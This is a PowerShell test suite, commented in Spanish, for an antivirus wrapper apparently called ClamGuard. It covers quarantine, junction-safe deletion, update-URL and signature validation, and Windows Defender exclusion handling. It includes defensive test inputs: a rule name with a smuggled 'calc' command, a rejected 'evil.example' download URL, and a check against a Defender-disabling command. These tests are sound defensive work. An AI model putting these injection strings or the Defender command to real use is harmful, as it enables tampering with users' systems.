<#
  Pruebas automaticas de ClamGuard.

  Carga el ejecutable compilado (por defecto dist\ClamGuard.Test.exe) y
  comprueba las protecciones de seguridad y las funciones que no necesitan
  ClamAV instalado ni permisos de administrador.

  Uso:
    .\build.ps1 -Test
    .\tools\test.ps1

  Devuelve codigo 0 si todo pasa y 1 si alguna prueba falla.
  El script se relanza en un proceso nuevo para que la carpeta de datos de
  prueba (CLAMGUARD_DATA) se aplique antes de cargar el ensamblado.
#>
param(
    [string]$Exe,
    [switch]$Inner
)

$ErrorActionPreference = 'Stop'
$root = Split-Path -Parent (Split-Path -Parent $MyInvocation.MyCommand.Path)
if (-not $Exe) { $Exe = Join-Path $root 'dist\ClamGuard.Test.exe' }
if (-not (Test-Path $Exe)) { throw "No existe $Exe. Ejecuta antes .\build.ps1 -Test" }

if (-not $Inner) {
    $work = Join-Path ([IO.Path]::GetTempPath()) ('cgtest-' + [Guid]::NewGuid().ToString('N'))
    New-Item -ItemType Directory -Path $work | Out-Null
    $env:CLAMGUARD_DATA = Join-Path $work 'ClamGuardData'
    $env:CLAMGUARD_NO_ELEVATE = '1'
    $env:CLAMGUARD_TEST_WORK = $work
    $ps = Join-Path $env:WINDIR 'System32\WindowsPowerShell\v1.0\powershell.exe'
    & $ps -NoProfile -ExecutionPolicy Bypass -File $MyInvocation.MyCommand.Path -Exe $Exe -Inner
    $code = $LASTEXITCODE
    Get-ChildItem $work -Recurse -Force -ErrorAction SilentlyContinue |
        Where-Object { $_.Attributes -band [IO.FileAttributes]::ReparsePoint } |
        ForEach-Object { cmd /c rmdir "$($_.FullName)" | Out-Null }
    Remove-Item -Recurse -Force $work -ErrorAction SilentlyContinue
    exit $code
}

# ---------------------------------------------------------------------------
# Proceso interno
# ---------------------------------------------------------------------------
$work = $env:CLAMGUARD_TEST_WORK
$asm = [Reflection.Assembly]::LoadFrom($Exe)
$script:failures = 0
$script:passed = 0

function Check([string]$name, [bool]$condition, [string]$detail = '') {
    if ($condition) {
        $script:passed++
        Write-Host "  [OK]   $name"
    } else {
        $script:failures++
        Write-Host "  [FAIL] $name $detail" -ForegroundColor Red
    }
}

function New-Junction([string]$link, [string]$target) {
    cmd /c mklink /J "$link" "$target" | Out-Null
    if (-not (Test-Path $link)) { throw "No se pudo crear la union $link" }
}

function Section([string]$title) { Write-Host ''; Write-Host "== $title" }

# Ninguna prueba corta procesos reales ni espera los 2 s
# del reintento: ganchos seguros (compilados, validos en cualquier hilo) para todo el archivo.
try {
    $safeRefDll = Join-Path $work 'ClamGuard.Ref0.dll'
    Copy-Item $Exe $safeRefDll -Force
    Add-Type -ReferencedAssemblies $safeRefDll -TypeDefinition @"
using System;
public static class TaSafe
{
    public static ClamGuard.KillReport NoStop(string path, string signature)
    {
        ClamGuard.KillReport r = new ClamGuard.KillReport();
        r.Note = string.Empty;
        return r;
    }
    public static void NoWait(TimeSpan t) { }
    public static Func<string, string, ClamGuard.KillReport> Stop() { return NoStop; }
    public static Action<TimeSpan> Wait() { return NoWait; }
}
"@
    [ClamGuard.ThreatActions]::StopProcesses = [TaSafe]::Stop()
    [ClamGuard.ThreatActions]::StopConfirmedProcesses = [TaSafe]::Stop()
    [ClamGuard.ThreatActions]::Wait = [TaSafe]::Wait()
} catch {
    Write-Host "  [FAIL] Ganchos seguros de corte y reintento no disponibles: $($_.Exception.Message)" -ForegroundColor Red
    $script:failures++
}

# --- Carpetas de confianza ---------------------------------------------------
Section 'Carpetas de ejecutables de confianza'
$sys32 = Join-Path $env:WINDIR 'System32'
Check 'System32 es de confianza' ([ClamGuard.SecureFs]::IsTrustedExecutableDirectory($sys32, [string[]]@('cmd.exe')))
$userDir = Join-Path $work 'userdir'
New-Item -ItemType Directory $userDir | Out-Null
Check 'Una carpeta del usuario no es de confianza' (-not [ClamGuard.SecureFs]::IsTrustedExecutableDirectory($userDir, [string[]]@()))
$fakeClam = Join-Path $work 'ClamAV'
New-Item -ItemType Directory $fakeClam | Out-Null
foreach ($n in 'clamscan.exe', 'freshclam.exe', 'clamd.exe') { Set-Content (Join-Path $fakeClam $n) 'x' }
Check 'Un ClamAV falso en carpeta del usuario se rechaza' (-not [ClamGuard.AppPaths]::IsTrustedClamAvDir($fakeClam))
Check 'FindClamAvDirectory ignora la ruta preferida no segura' ([ClamGuard.AppPaths]::FindClamAvDirectory($fakeClam) -ne $fakeClam)

# --- Operaciones por handle ---------------------------------------------------
Section 'Operaciones resistentes a uniones y enlaces'
$real = Join-Path $work 'real'; $secret = Join-Path $work 'secret'
New-Item -ItemType Directory $real, $secret | Out-Null
Set-Content (Join-Path $real 'a.txt') 'normal'
Set-Content (Join-Path $secret 'a.txt') 'PROTEGIDO'
$link = Join-Path $work 'link'
New-Junction $link $secret

$hasDelete = $false; $err = ''
$h = [ClamGuard.SecureFs]::OpenVerified((Join-Path $real 'a.txt'), $true, [ref]$hasDelete, [ref]$err)
Check 'OpenVerified abre una ruta normal' ($h -ne $null) $err
Check 'OpenVerified obtiene permiso de borrado' $hasDelete
if ($h) { $h.Dispose() }

$h = [ClamGuard.SecureFs]::OpenVerified((Join-Path $link 'a.txt'), $true, [ref]$hasDelete, [ref]$err)
Check 'OpenVerified rechaza una ruta que pasa por una union' ($h -eq $null)
if ($h) { $h.Dispose() }

$e = ''
Check 'IsDirectoryPathGenuine rechaza una union' (-not [ClamGuard.SecureFs]::IsDirectoryPathGenuine($link, [ref]$e))
Check 'IsDirectoryPathGenuine acepta una carpeta normal' ([ClamGuard.SecureFs]::IsDirectoryPathGenuine($real, [ref]$e))

$h = [ClamGuard.SecureFs]::OpenVerified((Join-Path $real 'a.txt'), $true, [ref]$hasDelete, [ref]$err)
$de = ''
$ok = [ClamGuard.SecureFs]::DeleteByHandle($h, [ref]$de); $h.Dispose()
Check 'DeleteByHandle borra el archivo verificado' ($ok -and -not (Test-Path (Join-Path $real 'a.txt'))) $de

# --- Cuarentena ----------------------------------------------------------------
Section 'Cuarentena'
$docs = Join-Path $work 'docs'
New-Item -ItemType Directory $docs | Out-Null
$sample = Join-Path $docs 'muestra.exe'
Set-Content $sample 'contenido de prueba'
$q = [ClamGuard.QuarantineStore]::QuarantineFile($sample, 'Test.Signature')
Check 'Cuarentena correcta' $q.Success $q.Error
Check 'El original se elimina' (-not (Test-Path $sample))
$payloads = Get-ChildItem (Join-Path $env:CLAMGUARD_DATA 'quarantine') -Filter *.qtn
Check 'La copia en cuarentena esta cifrada' (-not ((Get-Content $payloads[0].FullName -Raw) -match 'contenido de prueba'))
$rerr = ''
Check 'Restaurar desde la cuarentena' ([ClamGuard.QuarantineStore]::Restore($q.Entry, $false, [ref]$rerr)) $rerr
Check 'El contenido restaurado es identico' ((Get-Content $sample) -eq 'contenido de prueba')

Remove-Item -Recurse -Force $docs
New-Junction $docs $secret
$q2 = [ClamGuard.QuarantineStore]::QuarantineFile((Join-Path $docs 'a.txt'), 'Test.Signature')
Check 'Cuarentena a traves de una union se rechaza' (-not $q2.Success)
$sched = $false; $derr = ''
$d = [ClamGuard.QuarantineStore]::DeleteFilePermanently((Join-Path $docs 'a.txt'), 'Test.Signature', [ref]$sched, [ref]$derr)
Check 'Borrado a traves de una union se rechaza' (-not $d)
Check 'El archivo protegido sigue intacto' ((Get-Content (Join-Path $secret 'a.txt')) -eq 'PROTEGIDO')
Check 'No se restaura en System32' ([ClamGuard.SecureFs]::IsProtectedSystemLocation((Join-Path $sys32 'x.dll')))
Check 'No se restaura en la carpeta de datos' ([ClamGuard.SecureFs]::IsProtectedSystemLocation((Join-Path $env:CLAMGUARD_DATA 'x.exe')))

# --- Motor clamd suplantado ---------------------------------------------------------
Section 'Puerto de clamd'
$trustType = $asm.GetType('ClamGuard.ClamdTrust')
$flags = [Reflection.BindingFlags]'NonPublic,Static'
$listener = [System.Net.Sockets.TcpListener]::new([System.Net.IPAddress]::Loopback, 0)
$listener.Start()
$port = $listener.LocalEndpoint.Port
try {
    $pids = $trustType.GetMethod('ListenerPids', $flags).Invoke($null, @([int]$port))
    Check 'Se identifica el proceso que escucha en el puerto' ($pids -contains $PID) ("PIDs: " + ($pids -join ','))
    $image = $trustType.GetMethod('ProcessImage', $flags).Invoke($null, @([int]$PID))
    Check 'Se obtiene la ruta del ejecutable del proceso' ($image -like '*powershell.exe')
    [ClamGuard.ClamdTrust]::Invalidate()
    Check 'Un programa que no es clamd no es de confianza' (-not [ClamGuard.ClamdTrust]::IsTrusted($port))
    $scan = [ClamGuard.ClamAv]::ScanBytes([byte[]](1, 2, 3), $port, 2000)
    Check 'No se envian datos a un clamd no fiable' ($scan.Error -like '*no es de confianza*')
} finally {
    $listener.Stop()
}

# --- Validaciones -------------------------------------------------------------------
Section 'Validaciones'
Check 'URL de firmas https valida' ([ClamGuard.AppSettings]::IsValidSignatureUrl('https://example.org/x/sigs.ndb'))
Check 'URL de firmas http rechazada' (-not [ClamGuard.AppSettings]::IsValidSignatureUrl('http://example.org/sigs.ndb'))
Check 'URL de firmas .exe rechazada' (-not [ClamGuard.AppSettings]::IsValidSignatureUrl('https://example.org/x.exe'))
Check 'URL de firmas con comillas rechazada' (-not [ClamGuard.AppSettings]::IsValidSignatureUrl('https://example.org/a".ndb'))
Check 'Actualizacion: dominio ajeno rechazado' (-not [ClamGuard.UpdateChecker]::IsAllowedUrl('https://evil.example/ClamGuard.zip'))
Check 'Actualizacion: repositorio parecido rechazado' (-not [ClamGuard.UpdateChecker]::IsAllowedUrl(('https://github.com/' + [ClamGuard.UpdateChecker]::Repo + 'X/x.zip')))
Check 'Actualizacion: repositorio oficial aceptado' ([ClamGuard.UpdateChecker]::IsAllowedUrl(('https://github.com/' + [ClamGuard.UpdateChecker]::Repo + '/releases/download/v9.9.9/x.zip')))
Check 'Actualizacion: ruta con .. que sale del repositorio rechazada' (-not [ClamGuard.UpdateChecker]::IsAllowedUrl(('https://github.com/' + [ClamGuard.UpdateChecker]::Repo + '/../../otro/ClamGuard/x.zip')))
$safe = [ClamGuard.Firewall]::SafeRuleName('CG-"x" & calc %PATH% | y > z')
Check 'Nombre de regla sin caracteres peligrosos' ($safe -notmatch '["&%|<>^]') $safe
Check 'Carpeta de datos propia reconocida' ([ClamGuard.SecureFs]::IsOwnDataDirectory($env:CLAMGUARD_DATA))
Check 'Documentos no es una carpeta de datos propia' (-not [ClamGuard.SecureFs]::IsOwnDataDirectory([Environment]::GetFolderPath('MyDocuments')))
Check 'La raiz de una unidad no es carpeta de datos propia' (-not [ClamGuard.SecureFs]::IsOwnDataDirectory('C:\'))

# --- Configuracion ------------------------------------------------------------------
Section 'Configuracion'
$legacy = '{"ClamAvDirectory":"","PauseDefender":true,"MonitorPaths":[],"QuickScanPaths":[]}'
[IO.File]::WriteAllText((Join-Path $env:CLAMGUARD_DATA 'settings.json'), $legacy)
$st = [ClamGuard.AppSettings]::Load()
Check 'Migracion: se desactiva la pausa de Defender' (-not $st.PauseDefender)
Check 'Migracion: version de configuracion actualizada' ($st.SettingsVersion -eq 3)
Check 'Migracion: se activa la proteccion en tiempo real' ($st.OnAccessEnabled -and $st.ScanRemovableDrives)
$st.PauseDefender = $true; $st.Save()
Check 'La pausa de Defender ya no se puede activar' (-not [ClamGuard.AppSettings]::Load().PauseDefender)
$exeText = [Text.Encoding]::Unicode.GetString([IO.File]::ReadAllBytes($Exe))
Check 'El programa no contiene la orden para desactivar Defender' ($exeText.IndexOf('DisableRealtimeMonitoring $true') -lt 0)
$s = New-Object ClamGuard.AppSettings
Check 'Pausa de Defender desactivada por defecto' (-not $s.PauseDefender)
$s.ExcludedExtensions = [System.Collections.Generic.List[string]]@('iso', '*.VHDX', 'a/b')
$s.ExcludedPaths = [System.Collections.Generic.List[string]]@('C:\Temp\vm')
$s.Normalize()
Check 'Exclusion por extension' ($s.IsUserExcluded('D:\x\disco.vhdx'))
Check 'Exclusion por carpeta' ($s.IsUserExcluded('C:\Temp\vm\a.exe'))
Check 'Una carpeta con nombre parecido no queda excluida' (-not $s.IsUserExcluded('C:\Temp\vmx\a.exe'))
Check 'Extension no valida descartada' ($s.ExcludedExtensions.Count -eq 2)

Section 'Arranque con Windows'
$sid = 'S-1-5-21-1-2-3-1001'
$xmlText = [ClamGuard.Deployment]::BuildTrayTaskXml('C:\Program Files\ClamGuard & Co\ClamGuard.exe', $sid)
$xmlOk = $true
try { $tx = [xml]$xmlText } catch { $xmlOk = $false }
Check 'El XML de la tarea de inicio es valido' $xmlOk
if ($xmlOk) {
    $ns = New-Object System.Xml.XmlNamespaceManager($tx.NameTable)
    $ns.AddNamespace('t', 'http://schemas.microsoft.com/windows/2004/02/mit/task')
    Check 'La tarea arranca con bateria' ($tx.SelectSingleNode('//t:DisallowStartIfOnBatteries', $ns).InnerText -eq 'false')
    Check 'La tarea no se detiene al desenchufar' ($tx.SelectSingleNode('//t:StopIfGoingOnBatteries', $ns).InnerText -eq 'false')
    Check 'La tarea no tiene limite de tiempo' ($tx.SelectSingleNode('//t:ExecutionTimeLimit', $ns).InnerText -eq 'PT0S')
    Check 'La tarea se dispara al iniciar sesion el usuario' ($tx.SelectSingleNode('//t:LogonTrigger/t:UserId', $ns).InnerText -eq $sid)
    Check 'La tarea abre el mismo ejecutable en la bandeja' (($tx.SelectSingleNode('//t:Exec/t:Command', $ns).InnerText -eq 'C:\Program Files\ClamGuard & Co\ClamGuard.exe') -and ($tx.SelectSingleNode('//t:Exec/t:Arguments', $ns).InnerText -eq '--tray'))
    Check 'La tarea se ejecuta elevada sin UAC' ($tx.SelectSingleNode('//t:RunLevel', $ns).InnerText -eq 'HighestAvailable')
}
Check 'Una tarea de inicio por usuario' ([ClamGuard.Deployment]::TrayTaskNameFor($sid) -eq "ClamGuard Bandeja ($sid)")

Section 'Deteccion de Windows Defender'
if (Get-Service WinDefend -ErrorAction SilentlyContinue) {
    $sw = [Diagnostics.Stopwatch]::StartNew()
    $ds = [ClamGuard.Defender]::Query()
    $sw.Stop()
    Check 'Defender instalado se detecta como presente' ($ds.Available -and $ds.Present) ([ClamGuard.Defender]::Describe($ds))
    Check 'La consulta de Defender tarda menos de 15 s' ($sw.ElapsedMilliseconds -lt 15000) ("$($sw.ElapsedMilliseconds) ms")
} else {
    Write-Host '  (Windows Defender no esta instalado: se omite)'
}

Section 'Exclusiones de Windows Defender'
$plan = [ClamGuard.Defender]::BuildExclusionPlan((New-Object ClamGuard.AppSettings), $false)
$data = [ClamGuard.AppPaths]::DataDir.TrimEnd('\')
$expected = @('db', 'engine', 'temp', 'quarantine', 'iocs') | ForEach-Object { Join-Path $data $_ }
Check 'Se excluyen solo las carpetas internas' (($plan.Paths.Count -eq 5) -and (@($expected | Where-Object { $plan.Paths -notcontains $_ }).Count -eq 0)) ($plan.Paths -join '; ')
Check 'No se excluye la carpeta de datos entera' ($plan.Paths -notcontains $data)
Check 'No se excluyen las descargas' (@($plan.Paths | Where-Object { $_ -like '*downloads*' }).Count -eq 0)
Check 'La exclusion antigua de la carpeta de datos se retira' ($plan.LegacyPaths -contains $data)
Check 'Sin ClamGuard instalado no se excluye el programa de prueba' (@($plan.Processes | Where-Object { $_ -like '*ClamGuard.Test.exe' }).Count -eq 0)
$removal = [ClamGuard.Defender]::BuildExclusionPlan((New-Object ClamGuard.AppSettings), $true)
Check 'Al desinstalar se retira la exclusion del programa instalado' (@($removal.Processes | Where-Object { $_ -like '*\ClamGuard\ClamGuard.exe' }).Count -eq 1)

Section 'Archivos de Windows Defender'
$mpcmd = Join-Path $env:ProgramFiles 'Windows Defender\MpCmdRun.exe'
$defData = Join-Path $env:ProgramData 'Microsoft\Windows Defender'
Check 'Las definiciones de Defender son de Defender' ([ClamGuard.DefenderPaths]::IsDefenderPath((Join-Path $defData 'Definition Updates\x\mpavbase.vdm')))
Check 'La cuarentena de Defender es de Defender' ([ClamGuard.DefenderPaths]::IsDefenderPath((Join-Path $defData 'Quarantine\a')))
Check 'Program Files\Windows Defender es de Defender' ([ClamGuard.DefenderPaths]::IsDefenderPath((Join-Path $env:ProgramFiles 'Windows Defender\MsMpEng.exe')))
Check 'Un nombre parecido no es de Defender' (-not [ClamGuard.DefenderPaths]::IsDefenderPath((Join-Path $env:ProgramData 'Microsoft\Windows Defenderx\a')))
Check 'Una carpeta del usuario no es de Defender' (-not [ClamGuard.DefenderPaths]::IsDefenderPath((Join-Path $work 'Windows Defender\a')))
Check 'Ruta vacia no es de Defender' (-not [ClamGuard.DefenderPaths]::IsDefenderPath($null))
if (Test-Path $mpcmd) {
    $q = [ClamGuard.QuarantineStore]::QuarantineFile($mpcmd, 'Win.Test.X')
    Check 'No se pone en cuarentena un archivo de Defender' ((-not $q.Success) -and ($q.Error -match 'Defender') -and (Test-Path $mpcmd)) $q.Error
    $sch = $false; $derr = ''
    $d = [ClamGuard.QuarantineStore]::DeleteFilePermanently($mpcmd, 'Win.Test.X', [ref]$sch, [ref]$derr)
    Check 'No se borra un archivo de Defender' ((-not $d) -and ($derr -match 'Defender') -and (Test-Path $mpcmd)) $derr
}
Check 'Error 225 (virus detectado) cuenta como bloqueo de antivirus' ([ClamGuard.ClamAv]::IsBlockedByAntivirus((New-Object IO.IOException('x', -2147024671))))
Check 'Error 226 (virus eliminado) cuenta como bloqueo de antivirus' ([ClamGuard.ClamAv]::IsBlockedByAntivirus((New-Object IO.IOException('x', -2147024670))))
Check 'Un archivo en uso no es bloqueo de antivirus' (-not [ClamGuard.ClamAv]::IsBlockedByAntivirus((New-Object IO.IOException('x', -2147024864))))
Check 'Acceso denegado no es bloqueo de antivirus' (-not [ClamGuard.ClamAv]::IsBlockedByAntivirus((New-Object UnauthorizedAccessException('x'))))
Check 'Un 225 sin HRESULT de Win32 no es bloqueo de antivirus' (-not [ClamGuard.ClamAv]::IsBlockedByAntivirus((New-Object IO.IOException('x', 225))))
$rmPlan = [ClamGuard.Defender]::BuildExclusionPlan((New-Object ClamGuard.AppSettings), $true)
$candClamd = @([ClamGuard.AppPaths]::ClamAvCandidates() | ForEach-Object { Join-Path $_ 'clamd.exe' })
Check 'Al retirar se incluyen los procesos de todas las ubicaciones de ClamAV' (@($candClamd | Where-Object { $rmPlan.Processes -contains $_ }).Count -eq $candClamd.Count)
[ClamGuard.ResidentService]::BeginUninstall()
$supOn = [ClamGuard.ResidentService]::Suppressed
[ClamGuard.ResidentService]::EndUninstall()
Check 'La desinstalacion bloquea y luego libera el residente' ($supOn -and (-not [ClamGuard.ResidentService]::Suppressed))
[ClamGuard.StateStore]::Mutate([Action[ClamGuard.AppState]]{ param($s) $s.LegacyDefenderExclusionsRemoved = $true })
Check 'Las exclusiones antiguas se retiran una sola vez (estado guardado)' ([ClamGuard.StateStore]::Load().LegacyDefenderExclusionsRemoved)
Check 'Acerca de ya no habla de pausar Defender' (-not ([IO.File]::ReadAllText($Exe, [Text.Encoding]::Unicode) -match 'lo pausa y lo reactiva'))
$applyLog = New-Object System.Collections.Generic.List[string]
$logger = [Action[ClamGuard.LogLevel, string]]{ param($l, $m) $applyLog.Add("$l|$m") }
$null = [ClamGuard.ThreatActions]::Apply((New-Object ClamGuard.AppSettings), (Join-Path $work 'no-existe.exe'), 'Win.Test.X', $logger)
Check 'Si otro antivirus ya borro el archivo no es un error' ((@($applyLog | Where-Object { $_ -like 'Error|*' }).Count -eq 0) -and (@($applyLog | Where-Object { $_ -like '*Windows Defender*' }).Count -eq 1)) ($applyLog -join ' / ')

Section 'Actualizacion diaria'
$DU = [ClamGuard.DailyUpdate]
$now = Get-Date '2026-12-08 10:00'
Check 'Sin fecha toca actualizar' ($DU::IsDue($null, $now))
Check 'Hecho hoy no toca' (-not $DU::IsDue('2026-12-08', $now))
Check 'Hecho ayer toca' ($DU::IsDue('2026-12-07', $now))
Check 'Fecha futura (reloj atrasado) toca' ($DU::IsDue('2026-12-09', $now))
Check 'Fecha ilegible toca' ($DU::IsDue('basura', $now))
Check 'Reintentos: 15 min, 1 h y 3 h' (($DU::RetryDelay(1).TotalMinutes -eq 15) -and ($DU::RetryDelay(2).TotalHours -eq 1) -and ($DU::RetryDelay(5).TotalHours -eq 3))
Check 'Version nueva: se intenta' ($DU::ShouldTrySelfUpdate('1.3.0', '1.2.9', 2))
Check 'Misma version dos veces: no se insiste' (-not $DU::ShouldTrySelfUpdate('1.3.0', '1.3.0', 2))
Check 'Misma version una vez: se reintenta' ($DU::ShouldTrySelfUpdate('1.3.0', '1.3.0', 1))
$ds = New-Object ClamGuard.AppState
$ds.DailyAppDate = '2026-12-08'; $ds.DailyEngineDate = '2026-12-08'; $ds.DailyDbDate = '2026-12-08'
Check 'Todo hecho hoy: no se ejecuta' (-not $DU::ShouldRun($ds, $now, $now.ToUniversalTime()))
$ds.DailyDbDate = '2026-12-07'; $ds.DailyAttempts = 1; $ds.DailyLastAttemptUtc = [ClamGuard.AppState]::ToUtc($now.AddMinutes(-5))
Check 'Fallo hace 5 min: se espera' (-not $DU::ShouldRun($ds, $now, $now.ToUniversalTime()))
$ds.DailyLastAttemptUtc = [ClamGuard.AppState]::ToUtc($now.AddMinutes(-20))
Check 'Fallo hace 20 min: se reintenta' ($DU::ShouldRun($ds, $now, $now.ToUniversalTime()))
$ds.DailyAttempts = 3; $ds.DailyLastAttemptUtc = [ClamGuard.AppState]::ToUtc($now.AddDays(-1))
Check 'Fallos de ayer no alargan la espera de hoy' (($DU::EffectiveAttempts($ds, $now) -eq 0) -and $DU::ShouldRun($ds, $now, $now.ToUniversalTime()))
$ds.DailyLastAttemptUtc = [ClamGuard.AppState]::ToUtc($now.AddHours(-2))
Check 'Tres fallos hoy hace 2 h: se espera a las 3 h' (-not $DU::ShouldRun($ds, $now, $now.ToUniversalTime()))
Check 'No hay actualizacion diaria en curso' (-not $DU::IsRunning)
[ClamGuard.ResidentService]::BeginUninstall()
$serr = ''
$startedDuringUninstall = [ClamGuard.ResidentService]::Start([ref]$serr)
[ClamGuard.ResidentService]::EndUninstall()
Check 'Durante la desinstalacion no se arranca el residente' (-not $startedDuringUninstall) $serr
$r = $DU::Run((New-Object ClamGuard.AppSettings), [Threading.CancellationToken]::None, $null, $null)
Check 'La compilacion de prueba no se autoactualiza' ((-not $r.RestartRequired) -and (-not $r.Pending))
[ClamGuard.StateStore]::Mutate([Action[ClamGuard.AppState]]{ param($s) $s.DailyDbDate = '2026-12-08'; $s.SelfUpdateTriedCount = 2 })
$rs = [ClamGuard.StateStore]::Load()
Check 'El estado diario se guarda' (($rs.DailyDbDate -eq '2026-12-08') -and ($rs.SelfUpdateTriedCount -eq 2))
$extSer = New-Object System.Runtime.Serialization.Json.DataContractJsonSerializer([ClamGuard.AppState])
$extIn = New-Object IO.MemoryStream(,[Text.Encoding]::UTF8.GetBytes('{"LastUpdateUtc":"x","CampoDeUnaVersionFutura":"conservado"}'))
$extObj = $extSer.ReadObject($extIn)
$extOut = New-Object IO.MemoryStream; $extSer.WriteObject($extOut, $extObj)
Check 'Un campo de una version mas nueva se conserva al guardar el estado' ([Text.Encoding]::UTF8.GetString($extOut.ToArray()) -match 'CampoDeUnaVersionFutura')
Check 'Version de ClamAV del instalador' ([ClamGuard.ClamInstaller]::ParseClamVersion('clamav-1.5.4.win.x64.msi') -eq [Version]'1.5.4')
Check 'Version de ClamAV de la etiqueta' ([ClamGuard.ClamInstaller]::ParseClamVersion('clamav-1.10.2') -eq [Version]'1.10.2')
Check 'Nombre sin version: nulo' ($null -eq [ClamGuard.ClamInstaller]::ParseClamVersion('instalador.msi'))
Check 'Version de ClamAV con sufijo rc' ([ClamGuard.ClamInstaller]::ParseClamVersion('clamav-1.5.4-rc1.win.x64.msi') -eq [Version]'1.5.4')
Check 'Version de ClamAV de dos partes' ([ClamGuard.ClamInstaller]::ParseClamVersion('clamav-1.5.win.x64.msi') -eq [Version]'1.5')
Check 'IsNewer: 1.3.0 > 1.2.0' ([ClamGuard.UpdateChecker]::IsNewer('1.3.0', '1.2.0'))
Check 'IsNewer: v1.3 > 1.2.9' ([ClamGuard.UpdateChecker]::IsNewer('v1.3', '1.2.9'))
Check 'IsNewer: igual no' (-not [ClamGuard.UpdateChecker]::IsNewer('1.2.0', '1.2.0'))
Check 'IsNewer: basura no' (-not [ClamGuard.UpdateChecker]::IsNewer('abc', '1.2.0'))
Check 'Se actualiza desde un unico repositorio' ([ClamGuard.UpdateChecker]::Repo -match '^[^/]+/ClamGuard$')

Section 'Firma de las versiones'
$csp = New-Object System.Security.Cryptography.CspParameters 24
$csp.Flags = [System.Security.Cryptography.CspProviderFlags]::CreateEphemeralKey
$testKey = New-Object System.Security.Cryptography.RSACryptoServiceProvider 2048, $csp
$sumsText = ('a' * 64) + '  ClamGuard-1.3.0-win.zip' + "`n" + ('b' * 64) + '  ClamGuard.exe' + "`n"
$sumsBytes = [Text.Encoding]::ASCII.GetBytes($sumsText)
$sigB64 = [Convert]::ToBase64String($testKey.SignData($sumsBytes, 'SHA256'))
$pub = $testKey.ToXmlString($false)
Check 'Firma valida se acepta' ([ClamGuard.ReleaseSignature]::Verify($sumsBytes, $sigB64, $pub))
$tampered = [Text.Encoding]::ASCII.GetBytes($sumsText.Replace('aaaa', 'aaab'))
Check 'Huellas alteradas se rechazan' (-not [ClamGuard.ReleaseSignature]::Verify($tampered, $sigB64, $pub))
Check 'Firmada con otra clave se rechaza' (-not [ClamGuard.ReleaseSignature]::Verify($sumsBytes, $sigB64))
Check 'Firma vacia o ilegible se rechaza' ((-not [ClamGuard.ReleaseSignature]::Verify($sumsBytes, '', $pub)) -and (-not [ClamGuard.ReleaseSignature]::Verify($sumsBytes, '%%%', $pub)))
$testKey.Dispose()
$parsed = [ClamGuard.ReleaseSignature]::ParseSums($sumsText + "zzz  malo`n" + ('c' * 64) + '  ..\fuera.exe')
Check 'Huellas: se leen las validas' (($parsed.Count -eq 2) -and ($parsed['ClamGuard.exe'] -eq ('b' * 64)))
Check 'Huellas: se ignoran rutas' (-not $parsed.ContainsKey('..\fuera.exe'))
$crlf = ('e' * 64) + ' *ClamGuard.exe' + "`r`n" + ('f' * 64) + '  ClamGuard-1.3.0-win.zip' + "`r`n"
$pc = [ClamGuard.ReleaseSignature]::ParseSums($crlf)
Check 'Huellas: CRLF y prefijo * se aceptan' (($pc['ClamGuard.exe'] -eq ('e' * 64)) -and ($pc['ClamGuard-1.3.0-win.zip'] -eq ('f' * 64)))
$dup = [ClamGuard.ReleaseSignature]::ParseSums(('1' * 64) + '  ClamGuard.exe' + "`n" + ('2' * 64) + '  ClamGuard.exe')
Check 'Huellas: un nombre repetido con huellas distintas no vale' (-not $dup.ContainsKey('ClamGuard.exe'))
$pubXml = [ClamGuard.ReleaseSignature]::PublicKeyXml
$pubRsa = New-Object System.Security.Cryptography.RSACryptoServiceProvider
$pubRsa.FromXmlString($pubXml)
Check 'La clave publica del proyecto se carga y es RSA 3072' ($pubRsa.KeySize -eq 3072)
$pubRsa.Dispose()
# Firma de extremo a extremo con tools\sign-release.ps1 y una clave de prueba.
$relDir = Join-Path $work 'release'; New-Item -ItemType Directory -Force -Path $relDir | Out-Null
Copy-Item $Exe (Join-Path $relDir 'ClamGuard.exe')
$relVer = ([Diagnostics.FileVersionInfo]::GetVersionInfo($Exe).FileVersion) -replace '\.0$', ''
$relZip = Join-Path $relDir ("ClamGuard-" + $relVer + "-win.zip")
Add-Type -AssemblyName System.IO.Compression
$exeBytes = [IO.File]::ReadAllBytes($Exe)
$zfs = [IO.File]::Open($relZip, 'Create'); $zarc = New-Object IO.Compression.ZipArchive($zfs, [IO.Compression.ZipArchiveMode]::Create)
$zst = $zarc.CreateEntry('ClamGuard.exe').Open(); $zst.Write($exeBytes, 0, $exeBytes.Length); $zst.Dispose(); $zarc.Dispose(); $zfs.Dispose()
$relSums = Join-Path $relDir 'SHA256SUMS.txt'
$sha = [Security.Cryptography.SHA256]::Create()
$exeLine = ([BitConverter]::ToString($sha.ComputeHash($exeBytes)) -replace '-', '').ToLowerInvariant() + '  ClamGuard.exe'
$zipLine = ([BitConverter]::ToString($sha.ComputeHash([IO.File]::ReadAllBytes($relZip))) -replace '-', '').ToLowerInvariant() + '  ' + (Split-Path $relZip -Leaf)
$lines = @($exeLine, $zipLine)
Set-Content -Path $relSums -Value $lines -Encoding ASCII
$kcsp = New-Object System.Security.Cryptography.CspParameters 24
$kcsp.Flags = [System.Security.Cryptography.CspProviderFlags]::CreateEphemeralKey
$krsa = New-Object System.Security.Cryptography.RSACryptoServiceProvider 3072, $kcsp
$keyFile = Join-Path $work 'test-key.xml'; [IO.File]::WriteAllText($keyFile, $krsa.ToXmlString($true))
$kpub = $krsa.ToXmlString($false); $krsa.Dispose()
$signScript = Join-Path $root 'tools\sign-release.ps1'
$ps = Join-Path $env:WINDIR 'System32\WindowsPowerShell\v1.0\powershell.exe'
& $ps -NoProfile -ExecutionPolicy Bypass -File $signScript -Sums $relSums -Key $keyFile | Out-Null
$sigOk = (Test-Path ($relSums + '.sig')) -and [ClamGuard.ReleaseSignature]::Verify([IO.File]::ReadAllBytes($relSums), [IO.File]::ReadAllText($relSums + '.sig'), $kpub)
Check 'sign-release.ps1 firma lo que ClamGuard verifica' $sigOk
Remove-Item ($relSums + '.sig') -ErrorAction SilentlyContinue
# Como la publica GitHub Actions: solo el ZIP y SHA256SUMS.txt.
Remove-Item (Join-Path $relDir 'ClamGuard.exe') -Force
& $ps -NoProfile -ExecutionPolicy Bypass -File $signScript -Sums $relSums -Key $keyFile | Out-Null
$zipOnlyOk = (Test-Path ($relSums + '.sig')) -and [ClamGuard.ReleaseSignature]::Verify([IO.File]::ReadAllBytes($relSums), [IO.File]::ReadAllText($relSums + '.sig'), $kpub)
Check 'sign-release.ps1 firma una version con solo el ZIP (comprueba el exe de dentro)' $zipOnlyOk
Remove-Item ($relSums + '.sig') -ErrorAction SilentlyContinue
